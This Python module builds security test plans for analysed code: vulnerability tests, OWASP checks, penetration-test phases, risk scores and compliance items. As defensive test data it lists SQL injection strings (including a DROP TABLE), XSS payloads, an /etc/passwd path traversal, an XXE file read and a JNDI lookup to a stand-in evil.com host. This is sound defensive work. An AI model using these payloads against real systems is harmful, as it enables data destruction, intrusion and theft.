"""
Security Test Generator Module
Generates security-focused test cases for code analysis
"""

from typing import Dict, List, Any
import re

class SecurityTestGenerator:
    def __init__(self):
        self.security_patterns = {
            'sql_injection': [
                r'SELECT.*FROM.*WHERE',
                r'INSERT.*INTO.*VALUES',
                r'UPDATE.*SET.*WHERE',
                r'DELETE.*FROM.*WHERE',
                r'execute\s*\(',
                r'query\s*\(',
                r'sql.*\+.*'
            ],
            'xss_vulnerabilities': [
                r'innerHTML\s*=',
                r'document\.write\s*\(',
                r'eval\s*\(',
                r'setTimeout\s*\(',
                r'setInterval\s*\(',
                r'<script.*>',
                r'javascript:'
            ],
            'authentication_issues': [
                r'password.*==',
                r'auth.*token',
                r'session.*id',
                r'login.*check',
                r'verify.*user',
                r'authenticate\s*\(',
                r'authorize\s*\('
            ],
            'input_validation': [
                r'input\s*\(',
                r'request\.get',
                r'request\.post',
                r'params\[',
                r'args\[',
                r'form\[',
                r'json\[',
                r'data\['
            ],
            'file_operations': [
                r'open\s*\(',
                r'file\s*\(',
                r'read\s*\(',
                r'write\s*\(',
                r'upload',
                r'download',
                r'path.*join'
            ],
            'crypto_operations': [
                r'encrypt\s*\(',
                r'decrypt\s*\(',
                r'hash\s*\(',
                r'md5\s*\(',
                r'sha\d+\s*\(',
                r'random\s*\(',
                r'secret.*key'
            ],
            'network_operations': [
                r'requests\.',
                r'urllib\.',
                r'http\.',
                r'socket\.',
                r'connect\s*\(',
                r'send\s*\(',
                r'recv\s*\('
            ]
        }
        
        self.owasp_top10 = [
            'injection',
            'broken_authentication',
            'sensitive_data_exposure',
            'xml_external_entities',
            'broken_access_control',
            'security_misconfiguration',
            'cross_site_scripting',
            'insecure_deserialization',
            'vulnerable_components',
            'insufficient_logging'
        ]
    
    def generate_security_tests(self, analysis: Dict) -> Dict[str, Any]:
        """Generate comprehensive security test cases"""
        security_tests = {
            'vulnerability_tests': self._generate_vulnerability_tests(analysis),
            'owasp_compliance_tests': self._generate_owasp_tests(analysis),
            'penetration_tests': self._generate_penetration_tests(analysis),
            'security_scan_results': self._analyze_security_risks(analysis),
            'compliance_requirements': self._identify_compliance_requirements(analysis),
            'security_recommendations': self._generate_security_recommendations(analysis)
        }
        
        return security_tests
    
    def _generate_vulnerability_tests(self, analysis: Dict) -> List[Dict[str, Any]]:
        """Generate tests for common vulnerabilities"""
        vulnerability_tests = []
        
        for function in analysis.get('functions', []):
            func_body = function.get('body', '')
            func_name = function['name']
            
            # SQL Injection Tests
            if self._has_sql_operations(func_body):
                vulnerability_tests.append({
                    'test_id': f'SEC_{func_name}_SQL_001',
                    'vulnerability_type': 'SQL Injection',
                    'test_title': f'Test {func_name} for SQL injection vulnerabilities',
                    'test_category': 'Security - SQL Injection',
                    'severity': 'Critical',
                    'owasp_category': 'A03:2021 – Injection',
                    'test_objective': 'Verify function properly sanitizes SQL inputs to prevent injection attacks',
                    'test_data': {
                        'malicious_inputs': [
                            "'; DROP TABLE users; --",
                            "' OR '1'='1",
                            "'; INSERT INTO users VALUES ('hacker', 'password'); --",
                            "' UNION SELECT * FROM sensitive_data --"
                        ]
                    },
                    'test_steps': [
                        f"Prepare malicious SQL injection payloads",
                        f"Call {func_name} with each malicious payload",
                        "Monitor database queries for injection attempts",
                        "Verify input sanitization prevents SQL injection",
                        "Check error messages don't reveal database structure"
                    ],
                    'expected_results': [
                        "Malicious SQL is properly escaped or rejected",
                        "No unauthorized database operations occur",
                        "Error messages are generic and safe",
                        "Function maintains data integrity"
                    ],
                    'automation_feasibility': 'High',
                    'tools_required': ['SQLMap', 'Burp Suite', 'OWASP ZAP']
                })
            
            # XSS Tests
            if self._has_web_output(func_body):
                vulnerability_tests.append({
                    'test_id': f'SEC_{func_name}_XSS_001',
                    'vulnerability_type': 'Cross-Site Scripting (XSS)',
                    'test_title': f'Test {func_name} for XSS vulnerabilities',
                    'test_category': 'Security - XSS',
                    'severity': 'High',
                    'owasp_category': 'A03:2021 – Injection',
                    'test_objective': 'Verify function properly encodes output to prevent XSS attacks',
                    'test_data': {
                        'xss_payloads': [
                            "<script>alert('XSS')</script>",
                            "javascript:alert('XSS')",
                            "<img src=x onerror=alert('XSS')>",
                            "';alert('XSS');//"
                        ]
                    },
                    'test_steps': [
                        "Prepare XSS payloads for different contexts",
                        f"Submit payloads to {func_name}",
                        "Check if output is properly encoded",
                        "Verify scripts don't execute in browser",
                        "Test both reflected and stored XSS scenarios"
                    ],
                    'expected_results': [
                        "All output is properly HTML encoded",
                        "JavaScript payloads don't execute",
                        "Special characters are escaped",
                        "Content Security Policy headers are present"
                    ],
                    'automation_feasibility': 'High',
                    'tools_required': ['OWASP ZAP', 'Burp Suite', 'XSStrike']
                })
            
            # Authentication Tests
            if self._has_authentication(func_body):
                vulnerability_tests.append({
                    'test_id': f'SEC_{func_name}_AUTH_001',
                    'vulnerability_type': 'Authentication Bypass',
                    'test_title': f'Test {func_name} authentication mechanisms',
                    'test_category': 'Security - Authentication',
                    'severity': 'Critical',
                    'owasp_category': 'A07:2021 – Identification and Authentication Failures',
                    'test_objective': 'Verify authentication cannot be bypassed or compromised',
                    'test_data': {
                        'bypass_attempts': [
                            "admin' --",
                            "' OR 1=1 --",
                            "null",
                            "empty_string",
                            "special_characters"
                        ]
                    },
                    'test_steps': [
                        "Attempt authentication bypass techniques",
                        "Test with invalid credentials",
                        "Check for timing attacks vulnerability",
                        "Verify password complexity requirements",
                        "Test account lockout mechanisms"
                    ],
                    'expected_results': [
                        "Authentication cannot be bypassed",
                        "Invalid attempts are properly logged",
                        "Account lockout prevents brute force",
                        "Timing attacks are mitigated"
                    ],
                    'automation_feasibility': 'Medium',
                    'tools_required': ['Hydra', 'Burp Suite', 'Custom scripts']
                })
            
            # Input Validation Tests
            if self._has_user_input(func_body):
                vulnerability_tests.append({
                    'test_id': f'SEC_{func_name}_INPUT_001',
                    'vulnerability_type': 'Input Validation',
                    'test_title': f'Test {func_name} input validation',
                    'test_category': 'Security - Input Validation',
                    'severity': 'High',
                    'owasp_category': 'A03:2021 – Injection',
                    'test_objective': 'Verify all user inputs are properly validated and sanitized',
                    'test_data': {
                        'malicious_inputs': [
                            "../../../etc/passwd",
                            "<?xml version='1.0'?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>",
                            "${jndi:ldap://evil.com/a}",
                            "{{7*7}}",
                            "eval('malicious_code')"
                        ]
                    },
                    'test_steps': [
                        "Submit various malicious input patterns",
                        "Test boundary conditions and edge cases",
                        "Verify input length restrictions",
                        "Check character encoding validation",
                        "Test file upload restrictions"
                    ],
                    'expected_results': [
                        "Invalid inputs are rejected",
                        "Error messages are safe and generic",
                        "No code execution occurs",
                        "File system access is restricted"
                    ],
                    'automation_feasibility': 'High',
                    'tools_required': ['Custom validation scripts', 'Fuzzing tools']
                })
        
        return vulnerability_tests
    
    def _generate_owasp_tests(self, analysis: Dict) -> List[Dict[str, Any]]:
        """Generate OWASP Top 10 compliance tests"""
        owasp_tests = []
        
        # A01:2021 – Broken Access Control
        owasp_tests.append({
            'owasp_id': 'A01:2021',
            'category': 'Broken Access Control',
            'test_cases': [
                {
                    'test_id': 'OWASP_A01_001',
                    'test_title': 'Verify proper access control implementation',
                    'test_steps': [
                        'Attempt to access restricted resources without authentication',
                        'Try to escalate privileges',
                        'Test horizontal privilege escalation',
                        'Verify role-based access controls'
                    ],
                    'expected_results': [
                        'Unauthorized access is denied',
                        'Privilege escalation is prevented',
                        'Users can only access their own data'
                    ]
                }
            ]
        })
        
        # A02:2021 – Cryptographic Failures
        if analysis.get('handles_personal_data', False):
            owasp_tests.append({
                'owasp_id': 'A02:2021',
                'category': 'Cryptographic Failures',
                'test_cases': [
                    {
                        'test_id': 'OWASP_A02_001',
                        'test_title': 'Verify sensitive data encryption',
                        'test_steps': [
                            'Check if sensitive data is encrypted at rest',
                            'Verify encryption in transit (TLS)',
                            'Test key management practices',
                            'Verify strong cryptographic algorithms'
                        ],
                        'expected_results': [
                            'Sensitive data is properly encrypted',
                            'Strong encryption algorithms are used',
                            'Keys are securely managed'
                        ]
                    }
                ]
            })
        
        # A03:2021 – Injection
        owasp_tests.append({
            'owasp_id': 'A03:2021',
            'category': 'Injection',
            'test_cases': [
                {
                    'test_id': 'OWASP_A03_001',
                    'test_title': 'Test for injection vulnerabilities',
                    'test_steps': [
                        'Test SQL injection in all input fields',
                        'Test NoSQL injection',
                        'Test command injection',
                        'Test LDAP injection'
                    ],
                    'expected_results': [
                        'All injection attempts are blocked',
                        'Input validation is comprehensive',
                        'Parameterized queries are used'
                    ]
                }
            ]
        })
        
        return owasp_tests
    
    def _generate_penetration_tests(self, analysis: Dict) -> List[Dict[str, Any]]:
        """Generate penetration testing scenarios"""
        pen_tests = []
        
        # Network penetration tests
        if analysis.get('has_api_endpoints', False):
            pen_tests.append({
                'test_type': 'API Penetration Testing',
                'test_id': 'PEN_API_001',
                'test_title': 'API Security Assessment',
                'methodology': 'OWASP API Security Top 10',
                'test_phases': [
                    {
                        'phase': 'Reconnaissance',
                        'activities': [
                            'API endpoint discovery',
                            'Documentation analysis',
                            'Technology stack identification'
                        ]
                    },
                    {
                        'phase': 'Vulnerability Assessment',
                        'activities': [
                            'Authentication bypass attempts',
                            'Authorization testing',
                            'Input validation testing',
                            'Rate limiting assessment'
                        ]
                    },
                    {
                        'phase': 'Exploitation',
                        'activities': [
                            'Privilege escalation attempts',
                            'Data extraction testing',
                            'Business logic bypass'
                        ]
                    }
                ],
                'tools_required': [
                    'Burp Suite Professional',
                    'OWASP ZAP',
                    'Postman',
                    'Custom scripts'
                ],
                'expected_duration': '2-3 days'
            })
        
        # Web application penetration tests
        if self._has_web_components(analysis):
            pen_tests.append({
                'test_type': 'Web Application Penetration Testing',
                'test_id': 'PEN_WEB_001',
                'test_title': 'Web Application Security Assessment',
                'methodology': 'OWASP Testing Guide',
                'test_phases': [
                    {
                        'phase': 'Information Gathering',
                        'activities': [
                            'Technology fingerprinting',
                            'Directory enumeration',
                            'Source code analysis'
                        ]
                    },
                    {
                        'phase': 'Authentication Testing',
                        'activities': [
                            'Credential testing',
                            'Session management testing',
                            'Password policy testing'
                        ]
                    },
                    {
                        'phase': 'Authorization Testing',
                        'activities': [
                            'Path traversal testing',
                            'Privilege escalation testing',
                            'Access control bypass'
                        ]
                    }
                ],
                'tools_required': [
                    'Burp Suite',
                    'Nikto',
                    'Dirb',
                    'SQLMap'
                ]
            })
        
        return pen_tests
    
    def _analyze_security_risks(self, analysis: Dict) -> Dict[str, Any]:
        """Analyze security risks in the code"""
        risks = {
            'high_risk_functions': [],
            'medium_risk_functions': [],
            'low_risk_functions': [],
            'security_score': 0,
            'risk_summary': {}
        }
        
        total_functions = len(analysis.get('functions', []))
        high_risk_count = 0
        medium_risk_count = 0
        
        for function in analysis.get('functions', []):
            func_body = function.get('body', '')
            func_name = function['name']
            
            risk_factors = []
            risk_level = 'low'
            
            # Check for high-risk patterns
            if self._has_sql_operations(func_body):
                risk_factors.append('SQL operations without proper sanitization')
                risk_level = 'high'
            
            if self._has_file_operations(func_body):
                risk_factors.append('File system operations')
                if risk_level != 'high':
                    risk_level = 'medium'
            
            if self._has_authentication(func_body):
                risk_factors.append('Authentication handling')
                risk_level = 'high'
            
            if self._has_crypto_operations(func_body):
                risk_factors.append('Cryptographic operations')
                if risk_level == 'low':
                    risk_level = 'medium'
            
            if self._has_network_operations(func_body):
                risk_factors.append('Network communications')
                if risk_level == 'low':
                    risk_level = 'medium'
            
            function_risk = {
                'function_name': func_name,
                'risk_level': risk_level,
                'risk_factors': risk_factors,
                'recommended_tests': self._get_recommended_security_tests(risk_factors)
            }
            
            if risk_level == 'high':
                risks['high_risk_functions'].append(function_risk)
                high_risk_count += 1
            elif risk_level == 'medium':
                risks['medium_risk_functions'].append(function_risk)
                medium_risk_count += 1
            else:
                risks['low_risk_functions'].append(function_risk)
        
        # Calculate security score (0-100)
        if total_functions > 0:
            risks['security_score'] = max(0, 100 - (high_risk_count * 20) - (medium_risk_count * 10))
        
        risks['risk_summary'] = {
            'total_functions': total_functions,
            'high_risk_count': high_risk_count,
            'medium_risk_count': medium_risk_count,
            'low_risk_count': total_functions - high_risk_count - medium_risk_count
        }
        
        return risks
    
    def _identify_compliance_requirements(self, analysis: Dict) -> List[Dict[str, Any]]:
        """Identify compliance requirements based on code analysis"""
        compliance_reqs = []
        
        # GDPR compliance
        if analysis.get('handles_personal_data', False):
            compliance_reqs.append({
                'regulation': 'GDPR',
                'requirements': [
                    'Data encryption at rest and in transit',
                    'Right to be forgotten implementation',
                    'Data breach notification procedures',
                    'Privacy by design principles'
                ],
                'test_requirements': [
                    'Verify personal data encryption',
                    'Test data deletion functionality',
                    'Validate consent management',
                    'Check data minimization practices'
                ]
            })
        
        # PCI DSS compliance
        if analysis.get('financial_operations', False):
            compliance_reqs.append({
                'regulation': 'PCI DSS',
                'requirements': [
                    'Secure payment data handling',
                    'Strong access controls',
                    'Regular security testing',
                    'Secure network architecture'
                ],
                'test_requirements': [
                    'Test payment data encryption',
                    'Verify access control mechanisms',
                    'Conduct penetration testing',
                    'Validate network segmentation'
                ]
            })
        
        # HIPAA compliance
        if analysis.get('healthcare_data', False):
            compliance_reqs.append({
                'regulation': 'HIPAA',
                'requirements': [
                    'PHI encryption and access controls',
                    'Audit logging and monitoring',
                    'Risk assessment procedures',
                    'Business associate agreements'
                ],
                'test_requirements': [
                    'Test PHI data protection',
                    'Verify audit trail completeness',
                    'Validate access controls',
                    'Check data integrity measures'
                ]
            })
        
        return compliance_reqs
    
    def _generate_security_recommendations(self, analysis: Dict) -> List[Dict[str, str]]:
        """Generate security improvement recommendations"""
        recommendations = []
        
        # General security recommendations
        recommendations.append({
            'category': 'Input Validation',
            'title': 'Implement Comprehensive Input Validation',
            'description': 'Validate all user inputs using whitelist approach and proper encoding',
            'priority': 'High',
            'implementation': 'Use parameterized queries, input sanitization libraries, and validation frameworks'
        })
        
        recommendations.append({
            'category': 'Authentication',
            'title': 'Strengthen Authentication Mechanisms',
            'description': 'Implement multi-factor authentication and secure session management',
            'priority': 'High',
            'implementation': 'Use strong password policies, secure session tokens, and proper logout functionality'
        })
        
        recommendations.append({
            'category': 'Authorization',
            'title': 'Implement Proper Access Controls',
            'description': 'Ensure principle of least privilege and role-based access control',
            'priority': 'High',
            'implementation': 'Use authorization frameworks, regular access reviews, and privilege escalation controls'
        })
        
        # Specific recommendations based on analysis
        if analysis.get('has_database_operations', False):
            recommendations.append({
                'category': 'Database Security',
                'title': 'Secure Database Operations',
                'description': 'Use parameterized queries and proper database access controls',
                'priority': 'Critical',
                'implementation': 'Implement prepared statements, database firewalls, and connection encryption'
            })
        
        if analysis.get('has_api_endpoints', False):
            recommendations.append({
                'category': 'API Security',
                'title': 'Implement API Security Best Practices',
                'description': 'Secure API endpoints with proper authentication and rate limiting',
                'priority': 'High',
                'implementation': 'Use API gateways, OAuth 2.0, rate limiting, and input validation'
            })
        
        return recommendations
    
    # Helper methods for pattern detection
    def _has_sql_operations(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['sql_injection'])
    
    def _has_web_output(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['xss_vulnerabilities'])
    
    def _has_authentication(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['authentication_issues'])
    
    def _has_user_input(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['input_validation'])
    
    def _has_file_operations(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['file_operations'])
    
    def _has_crypto_operations(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['crypto_operations'])
    
    def _has_network_operations(self, code: str) -> bool:
        return any(re.search(pattern, code, re.IGNORECASE) for pattern in self.security_patterns['network_operations'])
    
    def _has_web_components(self, analysis: Dict) -> bool:
        return analysis.get('has_api_endpoints', False) or any('web' in str(func).lower() for func in analysis.get('functions', []))
    
    def _get_recommended_security_tests(self, risk_factors: List[str]) -> List[str]:
        """Get recommended security tests based on risk factors"""
        tests = []
        
        for factor in risk_factors:
            if 'SQL' in factor:
                tests.extend(['SQL injection testing', 'Database security assessment'])
            elif 'File' in factor:
                tests.extend(['Path traversal testing', 'File upload security testing'])
            elif 'Authentication' in factor:
                tests.extend(['Authentication bypass testing', 'Session management testing'])
            elif 'Cryptographic' in factor:
                tests.extend(['Encryption strength testing', 'Key management assessment'])
            elif 'Network' in factor:
                tests.extend(['Network security testing', 'TLS/SSL assessment'])
        
        return list(set(tests))  # Remove duplicates